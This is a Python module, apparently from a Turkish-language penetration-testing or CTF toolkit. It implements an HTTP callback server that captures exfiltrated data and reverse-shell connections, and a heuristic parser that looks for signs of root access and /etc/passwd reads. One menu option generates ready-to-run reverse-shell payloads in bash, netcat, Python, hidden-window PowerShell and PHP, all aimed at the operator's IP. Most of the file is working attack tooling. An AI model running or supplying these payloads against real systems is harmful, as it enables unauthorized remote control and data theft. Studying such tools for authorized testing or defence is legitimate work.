#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Webhook/Callback Server
- Reverse shell callback'lerini yakalayın
- Data exfiltration endpoints
- Webhook logging
- JSON formatting
- Real-time monitoring
"""

import json
import socket
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime
from pathlib import Path
from core.ui import section, hdr, ok, warn, err, info, ask, C
from core.config import Config
from core.logger import add_finding


# Global callback storage
CALLBACKS = []
LOCK = threading.Lock()


class CallbackHandler(BaseHTTPRequestHandler):
    """HTTP request handler for webhooks/callbacks."""
    
    def do_GET(self):
        self._handle_request()
    
    def do_POST(self):
        self._handle_request()
    
    def do_PUT(self):
        self._handle_request()
    
    def _handle_request(self):
        """Handle incoming request."""
        timestamp = datetime.now().isoformat()
        
        # Request info
        callback_data = {
            "timestamp": timestamp,
            "method": self.command,
            "path": self.path,
            "remote_addr": self.client_address[0],
            "headers": dict(self.headers),
            "body": None
        }
        
        # Read body if present
        content_length = int(self.headers.get('Content-Length', 0))
        if content_length > 0:
            try:
                body = self.rfile.read(content_length)
                callback_data["body"] = body.decode('utf-8', errors='replace')
            except Exception:
                pass
        
        # Store callback
        with LOCK:
            CALLBACKS.append(callback_data)
        
        # Response
        response = json.dumps({"status": "received", "id": len(CALLBACKS)})
        self.send_response(200)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(response))
        self.end_headers()
        self.wfile.write(response.encode())
        
        # Log
        print(f"\n{C.GREEN}[CALLBACK #{len(CALLBACKS)}]{C.RESET} {callback_data['method']} {callback_data['path']} from {callback_data['remote_addr']}")
        if callback_data.get("body"):
            print(f"  Body: {callback_data['body'][:100]}")
    
    def log_message(self, format, *args):
        """Suppress default logging."""
        pass


def start_callback_server(host="0.0.0.0", port=8888):
    """Start the webhook/callback server."""
    try:
        server = HTTPServer((host, port), CallbackHandler)
        server_thread = threading.Thread(target=server.serve_forever, daemon=True)
        server_thread.start()
        
        ok(f"Callback server başlatıldı: http://0.0.0.0:{port}")
        info(f"Dış IP adresinizi kullanarak callback URL'sini oluşturun")
        
        return server
    except Exception as e:
        err(f"Server başlatılamadı: {e}")
        return None


def get_local_ip():
    """Get local IP address."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.connect(("8.8.8.8", 80))
        ip = sock.getsockname()[0]
        sock.close()
        return ip
    except Exception:
        return "127.0.0.1"


def export_callbacks_to_file():
    """Callbacks'leri dosyaya kaydet."""
    try:
        export_dir = Config.CASES_DIR / (Config.ACTIVE_CASE or "default") / "callbacks"
        export_dir.mkdir(parents=True, exist_ok=True)
        
        export_path = export_dir / f"callbacks_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        with LOCK:
            data = {
                "total_callbacks": len(CALLBACKS),
                "exported_at": datetime.now().isoformat(),
                "callbacks": CALLBACKS
            }
        
        with open(export_path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
        
        ok(f"Callbacks kaydedildi: {export_path}")
        return str(export_path)
    except Exception as e:
        err(f"Export hatası: {e}")
        return None


def view_callbacks():
    """Callbacks'leri görüntüle."""
    if not CALLBACKS:
        warn("Hiç callback alınmadı")
        return
    
    hdr(f"Toplam {len(CALLBACKS)} Callback")
    
    for i, cb in enumerate(CALLBACKS[-10:], 1):  # Show last 10
        print(f"\n{C.CYAN}[#{i}]{C.RESET} {cb['timestamp']}")
        print(f"  {cb['method']} {cb['path']} from {cb['remote_addr']}")
        if cb.get("body"):
            print(f"  Body: {cb['body'][:100]}")


def parse_reverse_shell_output(body):
    """Parse reverse shell command output."""
    # Ortak shell output pattern'larını ara
    indicators = {
        "uid": "User ID bulundu - Komut çalıştırıldı",
        "root": "Root erişimi tespit edildi",
        "passwd": "/etc/passwd dosyası okunmuş",
        "flag{": "Flag bulundu!",
        "command not found": "Komut yürütülemiyor"
    }
    
    detections = []
    for indicator, message in indicators.items():
        if indicator.lower() in body.lower():
            detections.append(message)
    
    return detections


def run_webhook_server_module():
    """Webhook/Callback Server modülü."""
    section("🪝 WEBHOOK/CALLBACK SERVER")
    
    opts = {
        "1": "Callback server başlat",
        "2": "Callbacks'leri görüntüle",
        "3": "Reverse shell payload'ı oluştur",
        "4": "Callbacks'leri dışa aktar",
        "0": "Geri"
    }
    
    for k, v in opts.items():
        print(f"  {C.YELLOW}[{k}]{C.RESET} {v}")
    
    ch = ask("Seçim: ")
    
    if ch == "0":
        return
    
    elif ch == "1":
        port = ask("Port [8888]: ") or "8888"
        try:
            port = int(port)
        except ValueError:
            port = 8888
        
        local_ip = get_local_ip()
        hdr(f"Callback Server")
        info(f"Local IP: {local_ip}")
        info(f"Callback URL: http://{local_ip}:{port}/shell")
        
        server = start_callback_server("0.0.0.0", port)
        if server:
            info("Server çalışıyor. Çıkmak için Ctrl+C basın.")
            try:
                while True:
                    input()
            except KeyboardInterrupt:
                print(f"\n{C.YELLOW}Server durduruldu.{C.RESET}")
                server.shutdown()
    
    elif ch == "2":
        view_callbacks()
    
    elif ch == "3":
        local_ip = get_local_ip()
        port = ask(f"Callback Port [{get_local_ip()}:8888]: ") or "8888"
        
        hdr("Reverse Shell Payload'ları")
        
        payloads = {
            "bash": f'bash -i >& /dev/tcp/{local_ip}/{port} 0>&1',
            "nc": f'nc -e /bin/bash {local_ip} {port}',
            "python": f'python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\'{local_ip}\',{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\'/bin/bash\',\'-i\'])"',
            "powershell": f'powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\'{local_ip}\',{port});$stream = $client.GetStream();[byte[]]$buffer = 0..65535|%{{0}};while(($i = $stream.Read($buffer,0,$buffer.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \'PS \' + (pwd).Path + \'> \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()',
            "php": f'php -r "$sock=fsockopen(\'{local_ip}\',{port});exec(\'/bin/bash -i <&3 >&3 2>&3\');"'
        }
        
        for name, payload in payloads.items():
            print(f"\n{C.CYAN}[{name.upper()}]{C.RESET}")
            print(f"{payload}")
            add_finding(f"Reverse Shell ({name}): {payload[:80]}")
    
    elif ch == "4":
        export_callbacks_to_file()
        view_callbacks()
